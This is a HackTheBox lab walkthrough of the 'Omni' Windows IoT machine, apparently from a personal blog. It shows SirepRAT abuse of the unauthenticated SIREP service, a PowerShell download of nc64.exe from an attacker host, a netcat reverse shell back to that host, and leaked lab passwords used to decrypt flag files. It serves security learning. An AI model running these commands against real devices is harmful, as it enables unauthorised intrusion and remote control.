---
title: "Hackthebox Omni Walkthrough"
description: "Hackthebox Omni Walkthrough"
date: 2026-11-11 11:14:09 +0530
categories: [Walkthrough]
tags: [hackthebox,Omni,Walkthrough,Windows]
image :
    path : /assets/img/omni/banner.png
---

- Omni is a Windows Easy Level Machine running Windows IoT Core . the device exposes the SIREP/WPCon management service , which i abuse with SirepRAT to get command execution as SYSTEM , then recover the app and administrator credentials from their encrypted PSCredential files to read both flags through the Device Portal .

## <span style="color: DarkSalmon;"><b># Enumeration</b></span>
-----

- nmap shows the Windows Device Portal on 8080 and , more interestingly , the Windows IoT SIREP server on 29820 .

```
$ nmap -sC -sV -p- 10.129.2.27 --min-rate=5000 -oN omni.nmap

135/tcp   open  msrpc
8080/tcp  open  upnp     Microsoft IIS httpd ( Windows Device Portal, Basic auth )
29817/tcp open  unknown
29819/tcp open  arcserve
29820/tcp open  ms-sirep Windows IoT SIREP server
```

![](/assets/img/omni/20260326105927.png)

## <span style="color: DarkSalmon;"><b># Foothold</b></span>
-----

- the SIREP service lets an unauthenticated client run commands on the device . i use SirepRAT to confirm file read and command execution .

```
$ python SirepRAT.py 10.129.2.27 GetFileFromDevice --remote_path "C:\Windows\System32\drivers\etc\hosts" --v
$ python SirepRAT.py 10.129.2.27 LaunchCommandWithOutput --return_output --cmd "C:\Windows\System32\cmd.exe" --args " /c set"
    USERNAME=omni$
```

- the stock `nc.exe` is x86 and won't run , so i push an x64 build , stage it in `C:\temp` and fire a reverse shell back to a penelope listener .

```
$ python SirepRAT.py 10.129.2.27 LaunchCommandWithOutput --as_logged_on_user --cmd "C:\Windows\System32\cmd.exe" --args " /c PowerShell.exe Invoke-WebRequest http://10.10.16.109:8000/nc64.exe -Outfile C:\temp\nc64.exe"
$ python SirepRAT.py 10.129.2.27 LaunchCommandWithOutput --cmd "C:\Windows\System32\cmd.exe" --args " /c PowerShell.exe C:\temp\nc64.exe 10.10.16.109 4444 -e Powershell.exe"
```

- hunting around , `C:\Data\Users\app` holds `user.txt` and `iot-admin.xml` , while the PackageManagement module hides a hidden `r.bat` that resets the app and administrator passwords on a loop .

```
PS C:\Program Files\WindowsPowerShell\Modules\PackageManagement> type r.bat
net user app mesh5143
net user administrator _1nt3rn37ofTh1nGz
```

## <span style="color: DarkSalmon;"><b># Privilege Escalation</b></span>
-----

- the flags are stored as encrypted PSCredential XML , and they only decrypt under the account that created them . the app flag decrypts as app , so i run the Import-CliXml trick in the Device Portal as app .

```
PS C:\Data\Users\app> $credential = Import-CliXml -Path C:\Data\Users\app\user.txt ; $credential.GetNetworkCredential().Password
```

- for root i log into the Device Portal as administrator with the password from `r.bat` and decrypt `root.txt` the same way .

![](/assets/img/omni/20260326120529.png)

```
PS C:\> Invoke-Command -ScriptBlock { $credential = Import-CliXml -Path C:\Data\Users\Administrator\root.txt ; $credential.GetNetworkCredential().Password }
```

- Omni done . an unauthenticated SIREP service abused with SirepRAT for SYSTEM-level command execution , a hidden `r.bat` leaking the account passwords , and the encrypted PSCredential flags decrypted under their owning accounts .

## <span style="color: DarkSalmon;"><b># Final Thoughts</b></span>
--------
I hope this blog continues to be helpful in your learning journey!. If you find this blog helpful, I’d love to hear your thoughts ; my inbox is always open for feedback. Please excuse any typos, and feel free to point them out so I can correct them. Thanks for understanding and happy learning!. You can contact me on Linkedin and Twitter <br>
[linkdin](https://www.linkedin.com/in/hitesh-sharma-413862245/) <br>
[Twitter](https://x.com/Archtrmntor)<br>
